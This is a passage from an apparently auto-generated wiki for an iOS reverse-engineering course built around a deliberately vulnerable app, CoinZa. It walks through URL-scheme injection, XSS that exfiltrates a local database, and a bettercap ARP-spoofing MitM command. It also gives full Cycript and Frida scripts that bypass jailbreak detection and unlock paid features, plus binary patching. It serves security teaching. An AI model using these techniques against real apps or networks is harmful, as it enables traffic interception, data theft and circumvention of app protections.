        V6["AFNetworking 2.5.1 Bug"]
    end
    
    subgraph "Attack Vectors"
        A1["Backend Data Access"]
        A2["Database Decryption"]
        A3["Network Traffic Interception"]
        A4["URL Scheme Injection"]
        A5["Local Storage Manipulation"]
        A6["Man-in-the-Middle Attack"]
    end
    
    V1-->A1
    V2-->A2
    V3-->A3
    V3-->A6
    V4-->A4
    V5-->A5
    V6-->A6
    
    A6-->A3
```

Sources: [Module-3/README.md:10-95](), [Module-3/Solutions.md:1-24]()

## Technical Mitigation Strategies

| Vulnerability | Mitigation Strategy |
|---------------|---------------------|
| Firebase Admin SDK Exposure | Move Firebase authentication to a secure backend server; implement proper authentication flow |
| Hardcoded SQLCipher Key | Generate unique encryption key per installation; store in iOS Keychain |
| Disabled ATS | Re-enable ATS; update backend servers to support strong TLS configurations |
| Client-side Pro Validation | Move validation to server-side; implement secure token-based authorization |
| AFNetworking 2.5.1 Bug | Update to latest AFNetworking version; implement certificate pinning |
| Custom URL Scheme | Implement proper input validation for URL scheme parameters |

Sources: [Module-3/Solutions.md:4-23]()

## Conclusion

The CoinZa application contains multiple vulnerabilities across its configuration, implementation, and dependencies. The most severe issues are the exposure of Firebase administrative credentials and the outdated AFNetworking library with known SSL validation vulnerabilities. These issues, combined with client-side validation flaws and misconfiguration, create a significant security risk for both the application and its users.

The vulnerabilities identified through static analysis provide entry points for potential exploitation, which will be covered in more detail in [Exploitation Techniques](#4.2).

---

# Page: Exploitation Techniques

# Exploitation Techniques

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Module-4/README.md](Module-4/README.md)

</details>



## Purpose and Scope

This document provides a technical examination of methods used to exploit vulnerabilities present in the CoinZa iOS application. The exploitation techniques covered include URL scheme injection, Cross-Site Scripting (XSS), Man-in-the-Middle (MitM) attacks, and runtime manipulation through Cycript and Frida. For information about the specific vulnerabilities in CoinZa, see [Vulnerabilities Overview](#4.1), and for details about bypassing jailbreak detection specifically, see [Jailbreak Detection Bypass](#4.3).

## Exploitation Workflow

The following diagram illustrates the general workflow for exploiting CoinZa vulnerabilities, showing the relationship between different exploitation techniques and their targets:

```mermaid
flowchart TD
    A["CoinZa Application"] --> B["Static Analysis"]
    B --> C["Vulnerability Identification"]
    C --> D["Exploitation Phase"]
    
    D --> D1["URL Scheme Injection"]
    D --> D2["XSS Exploitation"]
    D --> D3["MitM Attack"]
    D --> D4["Runtime Manipulation"]
    
    D1 --> E1["WebViewController Manipulation"]
    D2 --> E2["SQLCipher Database Extraction"]
    D3 --> E3["Traffic Interception"]
    D4 --> E4["Jailbreak Detection Bypass"]
    D4 --> E5["Pro Features Enablement"]
    
    E1 --> F["Impact Assessment"]
    E2 --> F
    E3 --> F
    E4 --> F
    E5 --> F
```

Sources: [Module-4/README.md:10-10](), [Module-4/README.md:33-480]()

## URL Scheme Injection

The CoinZa application implements a custom URL scheme handler that processes URLs starting with `coinza://`. Analysis of the application shows that when handling URLs containing the string "news", the application strips the prefix "news/" and passes the remaining content directly to a WebViewController without proper sanitization.

```mermaid
sequenceDiagram
    participant EA as "External Application"
    participant AS as "AppDelegate.application:openURL:options:"
    participant WV as "WebViewController"
    
    EA->>AS: "coinza://news/[arbitrary content]"
    Note over AS: Strips "news/" prefix
    AS->>WV: "configureWithHTMLString:[remaining content]"
    Note over WV: Renders HTML content without sanitization
    WV->>WV: Executes JavaScript in WebView context
```

To exploit this vulnerability:
1. Create a URL with the format `coinza://news/<HTML content with JavaScript>`
2. URL-encode the payload
3. Open the encoded URL in Safari
4. When prompted, allow the URL to open in CoinZa

This vulnerability permits execution of arbitrary JavaScript within the application's WebView context, enabling further attacks such as XSS.

Sources: [Module-4/README.md:33-69]()

## Cross-Site Scripting (XSS) Exploitation

Building on the URL scheme injection vulnerability, the XSS attack allows extraction of sensitive files from the application's sandbox due to insufficient WebView security configuration. Analysis of the application reveals the presence of an SQLCipher database in the Documents directory, which stores wallet information.

The key points in this vulnerability chain:

1. The WebView renders unsanitized user input from URL schemes
2. JavaScript running in the WebView can access the file system
3. The application stores sensitive data (SQLCipher database) in a predictable location
4. The database encryption key is hardcoded in the application's Info.plist

To exploit this vulnerability:
1. Create JavaScript that uses XMLHttpRequest to read the database file
2. Send the file contents to an attacker-controlled server
3. Combine this with the URL scheme injection to deliver the payload

Example structure of the exploit chain:

```mermaid
flowchart LR
    A["URL Scheme Trigger"] --> B["WebView with JavaScript"]
    B --> C["XMLHttpRequest to local files"]
    C --> D["Access to sqlcipher.db"]
    D --> E["Data exfiltration"]
    
    subgraph "Technical Implementation Details"
        C1["document.URL.split('/').slice(0, -1).join('/')"]
        C2["filePath = documentsPath + '/sqlcipher.db'"]
        C3["xmlhttp.open('GET', filePath)"]
        C4["xmlhttp.send(xmlhttp.responseText)"]
    end
```

Sources: [Module-4/README.md:71-147]()

## Man-in-the-Middle Attacks

The CoinZa application uses AFNetworking 2.5.1, which contains a known vulnerability in its SSL certificate validation. This allows attackers to perform Man-in-the-Middle attacks by serving fake TLS certificates that would normally be rejected.

Key vulnerability components:

1. AFNetworking 2.5.1 has a flaw in SSL validation
2. CoinZa downloads a whitepaper file in the `downloadWhitePaper:` method
3. The download occurs in the `viewDidLoad` method of `InitialViewController`
4. App Transport Security (ATS) is disabled in the application

```mermaid
sequenceDiagram
    participant C as "CoinZa App"
    participant M as "MitM Attacker"
    participant R as "GitHub Raw Content"
    
    C->>M: Request "coinza.html"
    Note over M: Presents fake TLS certificate
    M->>R: Forward request to real server
    R->>M: Return legitimate file
    Note over M: Modify content or inject malicious code
    M->>C: Return modified file
    Note over C: Processes file without validating certificate
```

To exploit this vulnerability:
1. Set up a Man-in-the-Middle proxy (e.g., bettercap)
2. Target the device's IP address
3. Enable HTTPS proxying with certificate spoofing
4. When CoinZa attempts to download the whitepaper, the proxy can serve malicious content

Sources: [Module-4/README.md:149-225]()

## Runtime Manipulation

Runtime manipulation techniques allow modification of the application's behavior during execution. Two primary tools are used for this purpose: Cycript and Frida.

```mermaid
flowchart TD
    A["Runtime Manipulation"] --> B["Cycript"]
    A --> C["Frida"]
    
    B --> D1["iOS < 11: Direct injection"]
    B --> D2["iOS 11.x: Injection via bfinject"]
    
    C --> E1["Jailbroken device: Direct use"]
    C --> E2["Non-jailbroken: FridaGadget.dylib insertion"]
    
    D1 --> F["Jailbreak Detection Bypass"]
    D2 --> F
    E1 --> F
    E2 --> F
    
    D1 --> G["Method Swizzling/Override"]
    D2 --> G
    E1 --> G
    E2 --> G
    
    F --> H["Unlock Application Features"]
    G --> I["Pro Version Enablement"]
```

Sources: [Module-4/README.md:227-230](), [Module-4/README.md:344-350]()

### Bypassing Jailbreak Detection with Cycript

The CoinZa application implements jailbreak detection in the `isJailbroken` method of the `Utils` class. When called from the `InitialViewController.viewDidLoad` method, it prevents the application from functioning on jailbroken devices.

To bypass this protection using Cycript:

1. Inject Cycript into the running application
2. Dismiss the alert controller using: 
   `[alert dismissViewControllerAnimated:YES completion:nil]`
3. Override the jailbreak detection method:
   `Utils.constructor.prototype['isJailbroken'] = function() { return NO; }`
4. Create and present a new instance of InitialViewController

The injection process varies based on iOS version, with iOS < 11 using direct SSH-based injection, and iOS 11.x using bfinject.

Sources: [Module-4/README.md:227-343]()

### Enabling Pro Features with Frida

Analysis of the application reveals that CoinZa implements a "Pro Version" check that provides a 20% balance bonus to users with Pro status. This check is performed client-side using a boolean value stored in NSUserDefaults.

To enable Pro features using Frida:

1. Connect to the application using Frida
2. Bypass jailbreak detection (similar to Cycript method)
3. Modify the NSUserDefaults value:
   ```javascript
   function setProVersion() {
       var userDefaultsClass = ObjC.classes.NSUserDefaults.standardUserDefaults();
       userDefaultsClass.setObject_forKey_('YES', 'isProVersion');
   }
   ```

When using a non-jailbroken device, the application must be modified to include the FridaGadget.dylib before installation.

Sources: [Module-4/README.md:344-480]()

## Exploitation Techniques Comparison

| Technique | Prerequisites | Impact | Complexity | Persistence |
|-----------|--------------|--------|------------|-------------|
| URL Scheme Injection | None | Medium - Executes JavaScript in WebView context | Low | None - Must be triggered each time |
| XSS Exploitation | URL scheme vulnerability | High - Can extract sensitive files | Medium | None - Must be triggered each time |
| MitM Attack | Network access, proxy tools | High - Can intercept and modify traffic | Medium | Temporary - Only during active MitM |
| Cycript (Jailbreak Bypass) | Jailbroken device or bfinject | Medium - Enables app functionality | Medium | Temporary - Until app restart |
| Frida (Pro Features) | Jailbroken device or modified IPA | High - Enables premium features | Medium | Can be persistent with NSUserDefaults |

Sources: [Module-4/README.md:33-480]()

## Recommended Exploitation Approach

For most effective exploitation of CoinZa, the following workflow is recommended:

```mermaid
flowchart TD
    A["Target Assessment"] --> B["Environment Setup"]
    B --> C["Technique Selection"]
    
    C --> D1["URL + XSS"]
    C --> D2["MitM"]
    C --> D3["Runtime Manipulation"]
    
    D1 --> E["Data Extraction"]
    D2 --> F["Traffic Modification"]
    D3 --> G["Feature Unlocking"]
    
    E --> H["Exploitation Complete"]
    F --> H
    G --> H
```

1. Start with URL scheme injection and XSS if extracting data is the primary goal
2. Use MitM attacks when targeting network communications
3. Apply runtime manipulation for bypassing protections and accessing premium features
4. Combine techniques for maximum impact (e.g., using MitM to deliver URL scheme payloads)

Sources: [Module-4/README.md:483-487]()

---

# Page: Jailbreak Detection Bypass

# Jailbreak Detection Bypass

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Module-4/README.md](Module-4/README.md)
- [Module-5/README.md](Module-5/README.md)

</details>



## Purpose and Scope

This document explains techniques to bypass jailbreak detection in iOS applications, specifically using the CoinZa application as a case study. We'll explore three different approaches: runtime manipulation with Cycript, runtime manipulation with Frida, and permanent binary patching with Hopper. These techniques allow access to restricted functionality in applications that implement jailbreak detection.

For information about other exploitation techniques in the CoinZa application, see [Exploitation Techniques](#4.2).

## Understanding Jailbreak Detection in CoinZa

Before bypassing jailbreak detection, we need to understand how it's implemented in the application. CoinZa checks for jailbreak status when the application launches and blocks the application's functionality if it detects a jailbroken device.

### Jailbreak Detection Flow

```mermaid
flowchart TD
    A["Application Launch"] --> B["InitialViewController.viewDidLoad()"]
    B --> C{"Utils.isJailbroken()"}
    C -->|"return true"| D["Show 'Sorry not sorry' Alert\nBlock Application Functionality"]
    C -->|"return false"| E["Initialize Normal App Functionality\ndownloadWhitePaper()"]
    
    style A stroke-width:1px
    style B stroke-width:1px
    style C stroke-width:2px
    style D stroke-width:1px
    style E stroke-width:1px
```

The application's jailbreak detection mechanism works as follows:

1. When the app starts, `InitialViewController.viewDidLoad()` is called
2. This method calls `Utils.isJailbroken()` to check if the device is jailbroken
3. If the device is jailbroken, it:
   - Sets the collection view to nil
   - Displays an alert saying "Sorry not sorry"
   - Blocks all functionality
4. If the device is not jailbroken, the application runs normally

Sources: [Module-4/README.md:230-238]()

## Method 1: Runtime Manipulation with Cycript

Cycript is a runtime manipulation tool that allows modification of iOS applications while they're running.

### Process Overview

```mermaid
flowchart TD
    A["Launch CoinZa on Jailbroken Device"] --> B["Connect to CoinZa with Cycript"]
    B --> C["Dismiss Alert Dialog"]
    C --> D["Override Utils.isJailbroken Method"]
    D --> E["Create & Present New InitialViewController"]
    E --> F["Access Full Application Functionality"]
    
    subgraph "Device Setup"
        G["SSH into Device via iTunnel"]
    end
    
    G --> A
```

### Step-by-Step Instructions

1. **SSH into your device**:
   - Run iTunnel to forward SSH traffic: `itnl --lport 2222 --iport 22`
   - Connect via SSH: `ssh -p 2222 root@localhost`

2. **Launch CoinZa** and **inject Cycript**:
   - For iOS < 11.0: `cycript -p CoinZa`
   - For iOS 11.x: Use bfinject: `cd /jb/bfinject` then `bash bfinject -P CoinZa -L cycript`

3. **Dismiss the jailbreak alert**:
   ```javascript
   cy$ var alert = choose(UIAlertController)[0]
   cy$ [alert dismissViewControllerAnimated:YES completion:nil]
   ```

4. **Override the jailbreak detection method**:
   ```javascript
   cy$ Utils.constructor.prototype['isJailbroken'] = function() { return NO; }
   ```

5. **Create and present a new InitialViewController**:
   ```javascript
   cy$ var storyBoard = [UIStoryboard storyboardWithName:@"Main" bundle:[NSBundle mainBundle]]
   cy$ var initVC = [storyBoard instantiateViewControllerWithIdentifier:@"InitialViewController"]
   cy$ navCon = [[UINavigationController alloc] initWithRootViewController:initVC]
   cy$ var app = [UIApplication sharedApplication]
   cy$ var del = [app delegate]
   cy$ del.window.rootViewController = navCon
   ```

Sources: [Module-4/README.md:228-342]()

## Method 2: Runtime Manipulation with Frida

Frida provides similar functionality to Cycript but with a more modern JavaScript API and cross-platform support.

### Process Overview

```mermaid
flowchart TD
    A["Launch CoinZa on Device"] --> B["Connect to CoinZa with Frida"]
    B --> C["Execute Script to Bypass Detection"]
    C1["Dismiss Alert"] --> C2["Override isJailbroken Method"]
    C2 --> C3["Present New InitialViewController"]
    C --> C1
    C3 --> D["Access Full Application Functionality"]
    
    subgraph "Optional for Non-Jailbroken Devices"
        E["Insert FridaGadget.dylib into IPA"]
        F["Repackage & Install Modified IPA"]
    end
    
    E --> F --> A
```

### Setup for Non-Jailbroken Devices

If your device is not jailbroken or your jailbreak doesn't include Cydia:

1. Download FridaGadget.dylib from [Frida's build server](https://build.frida.re/frida/ios/lib/)
2. Unzip the CoinZa.ipa and add FridaGadget.dylib to the Frameworks folder
3. Use insert_dylib to inject the dylib into the binary:
   ```bash
   insert_dylib --strip-codesig --inplace '@executable_path/Frameworks/FridaGadget.dylib' Payload/CoinZa.app/CoinZa
   ```
4. Repackage the application and install with Cydia Impactor

### Frida Bypass Script

```javascript
// Dismiss alert
var alertController = ObjC.classes.UIAlertController
ObjC.choose(alertController, {
  onMatch: function (alert) {
    alert.dismissViewControllerAnimated_completion_(true, NULL);
    return 'stop';
  },
  onComplete: function () {
    console.log('[+] Done dismissing annoying alert!');
  }
});

// Override jailbreak detection
function bypassJailbreakDetection() {
  try {
    var hook = ObjC.classes.Utils['+ isJailbroken'];
    Interceptor.attach(hook.implementation, {
      onLeave: function(oldValue) {
        _newValue = ptr("0x0");
        oldValue.replace(_newValue);
      }
    });
  } catch(err) {
    console.log("[-] Error: " + err.message);
  }
}

// Present new view controller
function presentInitialVC() {
  var storyboardClass = ObjC.classes.UIStoryboard;
  var bundleClasss = ObjC.classes.NSBundle;
  var navConClass = ObjC.classes.UINavigationController;
  var applicationClass = ObjC.classes.UIApplication;

  var storyboard = storyboardClass.storyboardWithName_bundle_('Main',bundleClasss.mainBundle());
  var initialVC = storyboard.instantiateViewControllerWithIdentifier_('InitialViewController');

  var navCon = navConClass.alloc().initWithRootViewController_(initialVC);
  applicationClass.sharedApplication().keyWindow().rootViewController().presentViewController_animated_completion_(navCon, true, NULL);
}
```

Run this script with:
```bash
frida -U -l script.js CoinZa
```

Sources: [Module-4/README.md:378-480]()

## Method 3: Binary Patching

The most permanent solution is to patch the binary itself, which eliminates the need for runtime manipulation tools each time the app launches.

### Process Overview

```mermaid
flowchart LR
    A["Extract CoinZa Binary"] --> B["Open in Hopper"]
    B --> C["Locate Utils.isJailbroken"]
    C --> D["Identify Key Instructions"]
    D --> E["Patch Assembly Code"]
    E --> F["Produce New Executable"]
    F --> G["Repackage IPA"]
    G --> H["Install on Device"]
    
    subgraph "Key Instructions"
        I["orr w20, wzr, #0x1"]
        J["cset w20, eq"]
    end
    
    subgraph "Replaced With"
        K["movz w20, #0x0"]
    end
    
    D --- I
    D --- J
    E --- K
```

### Step-by-Step Instructions

1. **Load the CoinZa binary in Hopper**

2. **Locate the Utils.isJailbroken method**:
   - Search for the Utils class
   - Select the isJailbroken method
   - View in CFG mode

3. **Identify the key instructions that determine the return value**:
   - The method has two main exit points
   - When jailbreak is detected: `orr w20, wzr, #0x1` (sets register w20 to 1)
   - When no jailbreak is detected: `cset w20, eq` (sets register based on comparison)

4. **Patch the assembly code**:
   - Select the `orr` instruction
   - Press ⌥ + A or select Modify > Assemble instruction...
   - Replace with: `movz w20, #0x0`
   - Repeat for the `cset` instruction

5. **Generate the patched binary**:
   - Press ⇧ + ⌘ + E or select File > Produce New Executable...
   - Name it CoinZa and save

6. **Repackage the application**:
   - Replace the original binary in the CoinZa.app folder
   - Zip the application: `zip -qry CoinZa-Patched.ipa Payload`

7. **Install the patched application** using Cydia Impactor

Sources: [Module-5/README.md:1-49]()

## Comparison of Jailbreak Bypass Methods

| Method | Advantages | Limitations | Persistence |
|--------|------------|-------------|------------|
| **Cycript** | - Interactive console<br>- Simple syntax similar to Objective-C<br>- No app repackaging required | - Changes lost on app restart<br>- Limited to jailbroken devices<br>- Cannot modify app initialization logic | Temporary |
| **Frida** | - Modern JavaScript API<br>- Cross-platform<br>- Can work on non-jailbroken devices via FridaGadget | - Changes lost on app restart<br>- Requires script to run each time | Temporary |
| **Binary Patching** | - Permanent solution<br>- No need for runtime tools<br>- Works on both jailbroken and non-jailbroken devices | - Requires ARM assembly knowledge<br>- More complex setup<br>- App needs to be resigned | Permanent |

## Technical Implementation of Jailbreak Detection

The jailbreak detection in CoinZa is implemented in the `Utils` class with the `isJailbroken` method. This method performs multiple checks to detect jailbreak including:

```mermaid
flowchart TD
    A["Utils.isJailbroken()"] --> B{Multiple Checks}
    B --> C1["Check for Cydia Path"]
    B --> C2["Check for Common Jailbreak Files"]
    B --> C3["Check for Write Access to System Directories"]
    B --> C4["Check for SSH"]
    C1 -->|Found| D["Return TRUE (Jailbroken)"]
    C2 -->|Found| D
    C3 -->|Has Access| D
    C4 -->|Available| D
    C1 -->|Not Found| E["Continue to Next Check"]
    C2 -->|Not Found| E
    C3 -->|No Access| E
    C4 -->|Not Available| E
    E --> F["Return FALSE (Not Jailbroken)"]
```

When examining the method in Hopper, we can see that the detection logic ends up setting register `w20` to either `0x1` (true) or `0x0` (false) before returning.

Sources: [Module-4/README.md:230-238](), [Module-5/README.md:17-28]()

## Conclusion

Jailbreak detection is a common security measure implemented in iOS applications to prevent running on jailbroken devices. However, as demonstrated, there are multiple ways to bypass this detection:

1. **Runtime manipulation** with tools like Cycript and Frida provides temporary solutions that need to be reapplied each time the app launches
2. **Binary patching** offers a permanent solution by modifying the application's executable file directly

Each approach has its advantages and limitations, but all achieve the same goal of bypassing the jailbreak detection and enabling full application functionality on jailbroken devices.

The techniques described in this document are part of the broader iOS application reverse engineering process and should be used responsibly for educational purposes and legitimate security research.

---

# Page: Tools Reference

# Tools Reference

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [Module-1/README.md](Module-1/README.md)
- [Module-2/README.md](Module-2/README.md)
- [Module-3/README.md](Module-3/README.md)
- [Module-4/README.md](Module-4/README.md)

</details>



This document provides a comprehensive reference of the various tools used throughout the iOS reverse engineering process as taught in the RE-iOS-Apps course. It catalogs essential utilities for environment setup, application decryption, static analysis, dynamic analysis, and exploitation. For practical application of these tools in identifying specific vulnerabilities, see [Dynamic Analysis and Exploitation](#3.3).

## iOS Reverse Engineering Toolchain

The following diagram illustrates the categories of tools and their specific purposes within the iOS reverse engineering process:

```mermaid
graph TD
    subgraph "Environment Setup Tools"
        ES1["iTunnel"] --> ES11["SSH over USB Connection"]
        ES2["Cydia Impactor"] --> ES21["App Installation/Signing"]
    end

    subgraph "Decryption Tools"
        DT1["Clutch"] --> DT11["iOS < 11"]
        DT2["bfinject"] --> DT21["iOS 11.x"]
        DT3["frida-ios-dump"] --> DT31["iOS 12.x"]
        DT4["Bagbak"] --> DT41["iOS 8-13"]
    end

    subgraph "Static Analysis Tools"
        ST1["class-dump-z"] --> ST11["Objc Class Extraction"]
        ST2["Hopper"] --> ST21["Disassembly/Decompilation"]
        ST3["Ghidra"] --> ST31["Open Source Alternative"]
        ST4["momdec"] --> ST41["CoreData Model Analysis"]
    end

    subgraph "Dynamic Analysis Tools"
        DA1["Cycript"] --> DA11["Runtime Manipulation"]
        DA2["Frida"] --> DA21["Advanced Instrumentation"]
        DA3["Bettercap"] --> DA31["Network Attacks"]
    end

    subgraph "File Management Tools"
        FM1["iExplorer/iFunBox"] --> FM11["File System Access"]
    end
```

Sources: [Module-1/README.md:7-21]()

## iOS Reverse Engineering Process Flow

This flowchart demonstrates how different tools integrate into the complete iOS application reverse engineering workflow:

```mermaid
flowchart TD
    A["App Store iOS App"] --> B["Jailbroken iOS Device"]
    
    B --> C{"iOS Version"}
    C -->|"iOS < 11"| D1["Clutch"]
    C -->|"iOS 11.x"| D2["bfinject"]
    C -->|"iOS 12.x"| D3["frida-ios-dump"]
    C -->|"iOS 8-13"| D4["Bagbak"]
    
    D1 & D2 & D3 & D4 --> E["Decrypted IPA"]
    
    E --> F["Extract IPA Contents"]
    
    F --> G1["class-dump-z\nClass Structure Analysis"]
    F --> G2["Hopper/Ghidra\nDisassembly & Decompilation"]
    F --> G3["momdec\nCoreData Model Analysis"]
    
    G1 & G2 & G3 --> H["Static Analysis Findings"]
    
    B --> I1["Cycript\nRuntime Manipulation"]
    B --> I2["Frida\nScript Injection"]
    B --> I3["Bettercap\nMitM Attacks"]
    
    I1 & I2 & I3 --> J["Dynamic Analysis Findings"]
    
    H & J --> K["Security Vulnerability Identification"]
```

Sources: [Module-2/README.md:3-7](), [Module-3/README.md:3-5](), [Module-4/README.md:2-6]()

## Tool to Attack/Analysis Mapping

This diagram illustrates which tools are used for specific types of attacks or vulnerability analyses:

```mermaid
graph TD
    subgraph "Tools"
        T1["class-dump-z"]
        T2["Hopper/Ghidra"]
        T3["Cycript"]
        T4["Frida"]
        T5["Bettercap"]
    end
    
    subgraph "Attacks/Analyses"
        A1["Class/Method Enumeration"]
        A2["Hardcoded Secrets Detection"]
        A3["Jailbreak Detection Bypass"]
        A4["Runtime Manipulation"]
        A5["Man-in-the-Middle"]
        A6["SSL Pinning Bypass"]
        A7["URL Scheme Injection"]
        A8["XSS in WebViews"]
        A9["Client-side Authorization"]
    end
    
    T1 --> A1
    
    T2 --> A1
    T2 --> A2
    
    T3 --> A3
    T3 --> A4
    
    T4 --> A3
    T4 --> A4
    T4 --> A6
    T4 --> A9
    
    T5 --> A5
```

Sources: [Module-4/README.md:33-145](), [Module-4/README.md:227-343]()

## Environment Setup Tools

### iTunnel

iTunnel enables SSH connections over USB to iOS devices by forwarding SSH traffic through a USB connection.

#### Key Features:
- SSH over USB connection
- Traffic forwarding
- Works with all jailbroken iOS versions

#### Installation:
Download from [Google Code Archive](https://code.google.com/archive/p/iphonetunnel-usbmuxconnectbyport/downloads).

#### Basic Usage:
```bash
itnl --lport 2222 --iport 22
```
- `lport`: Local port on your computer
- `iport`: Target port on your iOS device (22 for SSH)

After running iTunnel, you can SSH into your device:
```bash
ssh -p 2222 root@localhost
```

Sources: [Module-1/README.md:9](), [Module-1/README.md:43-55]()

### Cydia Impactor

Cydia Impactor installs IPA files on iOS devices, signing the application with your Apple ID.

#### Key Features:
- Install IPA files on both jailbroken and non-jailbroken devices
- Automatic app signing
- Support for both free and paid developer accounts

#### Installation:
Download from [cydiaimpactor.com](http://www.cydiaimpactor.com/).

#### Basic Usage:
1. Connect your device to your computer
2. Open Cydia Impactor
3. Drag and drop the IPA file onto the Impactor window
4. Enter your Apple ID credentials
5. Wait for the installation to complete

#### Troubleshooting:
- For app-specific password issues: Generate an app-specific password for your Apple ID
- For certificate request issues: Use the "Revoke Certificates" option in the Xcode menu
- For trust issues: Approve the developer profile in iOS Settings → General → Profiles & Device Management

Sources: [Module-1/README.md:10](), [Module-4/README.md:14-30]()

## Application Decryption Tools

### Clutch

Clutch decrypts iOS applications by dumping the decrypted app from memory while it's running.

#### Key Features:
- Dumps decrypted application binaries
- Works directly on the device
- Simple command-line interface

#### Basic Usage:
```bash
Clutch -i      # List installed applications
Clutch -d 1    # Decrypt the application with index 1
```

#### Compatibility: 
Best for iOS versions older than 11.0.

Sources: [Module-1/README.md:22-23](), [Module-2/README.md:45-58]()

### bfinject

bfinject injects dynamic libraries into running iOS applications, enabling decryption and runtime manipulation.

#### Key Features:
- Injects libraries into running processes
- Supports decryption of iOS applications
- Supports Cycript injection

#### Basic Usage:
```bash
bash bfinject -P <app-name> -L decrypt   # Decrypt application
bash bfinject -P <app-name> -L cycript   # Inject Cycript
```

#### Compatibility: 
Designed for iOS 11.x, specifically for Electra and LiberiOS jailbreaks.

Sources: [Module-1/README.md:25-26](), [Module-2/README.md:79-88](), [Module-4/README.md:275-279]()

### frida-ios-dump

frida-ios-dump leverages Frida to dump decrypted iOS app binaries from memory automatically.

#### Key Features:
- Automates the decryption process
- Works over both USB and network connections
- Python-based with simple commands

#### Installation:
```bash
sudo pip install -r requirements.txt --upgrade
```

#### Basic Usage:
```bash
./dump.py -l                 # List installed applications
./dump.py <app-identifier>   # Decrypt the specified application
```

#### Compatibility: 
Works with iOS 12.x and requires Frida installed on the device.

Sources: [Module-1/README.md:28-30](), [Module-2/README.md:101-111]()

### Bagbak

Bagbak is a Node.js-based tool for decrypting iOS applications across a wide range of iOS versions.

#### Key Features:
- Support for iOS 8-13
- Support for decrypting app extensions
- No SSH required, only Frida
- Only depends on Node.js

#### Installation:
```bash
npm install -g bagbak
```

#### Basic Usage:
```bash
bagbak -l                                 # List available apps
bagbak [AppName or bundle identifier]     # Decrypt specified app
```

Sources: [Module-2/README.md:9-33]()

## Static Analysis Tools

### class-dump-z

class-dump-z extracts Objective-C class information from Mach-O files, helping understand application structure.

#### Key Features:
- Extracts class information, methods, and properties
- Generates header files for analysis
- Command-line interface

#### Basic Usage:
```bash
class-dump-z [binary file] > dump.txt   # Dump class information to a file
```

#### Compatibility: 
Works with Objective-C applications, has limited support for Swift applications.

Sources: [Module-1/README.md:19](), [Module-3/README.md:37-43]()

### Hopper Disassembler

Hopper is a reverse engineering tool that disassembles, decompiles, and allows debugging of ARM applications.

#### Key Features:
- Disassembles and decompiles ARM binaries
- Provides pseudo-code view
- Allows searching for strings and references
- Interactive Control Flow Graph visualization

#### Basic Usage:
1. Open Hopper and import the binary
2. Choose the architecture to disassemble
3. Use the Procedures tab to navigate methods
4. Use the Str tab to search for strings
5. Switch between assembly and pseudo-code view

#### Analysis Techniques:
- String search: Find sensitive information or debug functions
- Reference tracing: Track usage of specific strings or functions
- Pseudo-code analysis: Review decompiled logic for vulnerabilities

Sources: [Module-1/README.md:11-12](), [Module-3/README.md:47-69](), [Module-3/README.md:74-94]()

### Ghidra

Ghidra is an open-source software reverse engineering tool developed by the NSA, providing similar capabilities to Hopper.

#### Key Features:
- Free and open-source
- Cross-platform (Windows, Linux, macOS)
- Powerful decompiler
- Extensible plugin system

#### Basic Usage:
1. Create a new project
2. Import the binary
3. Analyze the binary with default analyzers
4. Navigate the Symbol Tree
5. Use the Decompiler to view C-like code

Sources: [Module-1/README.md:21](), [Module-3/README.md:99-137]()

### momdec

momdec decompiles CoreData model files (.momd) back into .xcdatamodel format viewable in Xcode.

#### Key Features:
- Decompiles Core Data models
- Allows inspection of database schemas
- Reveals data structures and relationships

#### Basic Usage:
```bash
momdec input.momd output.xcdatamodel
```

Sources: [Module-1/README.md:20](), [Module-3/README.md:27]()

## Dynamic Analysis Tools

### Cycript

Cycript is an interpretive language that bridges JavaScript and Objective-C, allowing runtime manipulation of iOS applications.

#### Key Features:
- Interactive console for runtime manipulation
- Hybrid of JavaScript and Objective-C syntax
- Allows inspection and modification of running apps

#### Basic Usage:
```bash
cycript -p CoinZa           # Attach to process by name
cycript -p 1427             # Attach to process by PID
```

For iOS 11.x with bfinject:
```bash
bash bfinject -P CoinZa -L cycript
cycript -r <Device-IP>:1337
```

#### Example Commands:
```javascript
// Find and dismiss an alert
var alert = choose(UIAlertController)[0]
[alert dismissViewControllerAnimated:YES completion:nil]

// Override a method
Utils.constructor.prototype['isJailbroken'] = function() { return NO; }
```

Sources: [Module-1/README.md:12](), [Module-4/README.md:228-342]()

### Frida

Frida is a dynamic instrumentation toolkit that injects JavaScript into running processes for advanced manipulation.

#### Key Features:
- Cross-platform support
- Scriptable with JavaScript
- Memory manipulation and function hooking
- Supports both USB and network connections

#### Installation:
On computer:
```bash
sudo pip install frida-tools
```
On iOS device (via Cydia):
Add the repo: `https://build.frida.re`

#### Basic Usage:
```bash
frida -U CoinZa                # Attach to process over USB
frida -U -l script.js CoinZa   # Run a script in a process
```

#### Example Script (Bypassing Jailbreak Detection):
```javascript
function bypassJailbreakDetection() {
    try {
        var hook = ObjC.classes.Utils['+ isJailbroken'];
        Interceptor.attach(hook.implementation, {
            onLeave: function(retval) {
                retval.replace(0x0);
            }
        });
    } catch(err) {
        console.log("[-] Error: " + err.message);
    }
}
bypassJailbreakDetection();
```

#### Example Script (Enabling Pro Features):
```javascript
function setProVersion() {
    var userDefaultsClass = ObjC.classes.NSUserDefaults.standardUserDefaults();
    userDefaultsClass.setObject_forKey_('YES', 'isProVersion');
}
setProVersion();
```

Sources: [Module-1/README.md:13-17](), [Module-4/README.md:344-480]()

### Bettercap

Bettercap is a network attack tool used for Man-in-the-Middle attacks, including SSL interception.

#### Key Features:
- Network sniffing
- ARP spoofing
- DNS spoofing
- HTTPS proxying with SSL stripping

#### Installation:
```bash
brew install bettercap      # On macOS with Homebrew
```

#### Basic Usage:
```bash
sudo bettercap -eval "set arp.spoof.targets <Device-IP>; arp.spoof on; https.proxy on" --debug
```

The command performs:
1. ARP spoofing targeted at the specified IP address
2. Enables HTTPS proxy for intercepting SSL traffic
3. Provides debug output for monitoring the attack

Sources: [Module-1/README.md:18](), [Module-4/README.md:186-224]()

## File Management Tools

### iExplorer/iFunBox

These utilities provide GUI access to the iOS filesystem from your computer.

#### Key Features:
- Browse iOS file system
- Extract files from iOS devices
- View application data
- Alternative to SCP for file transfer

#### Use Cases:
- Retrieving decrypted IPAs when SCP isn't working
- Browsing application storage directories
- Examining application data files

Sources: [Module-2/README.md:163]()

## Version-Specific Tool Compatibility Table

This table summarizes which decryption tools are compatible with different iOS versions:

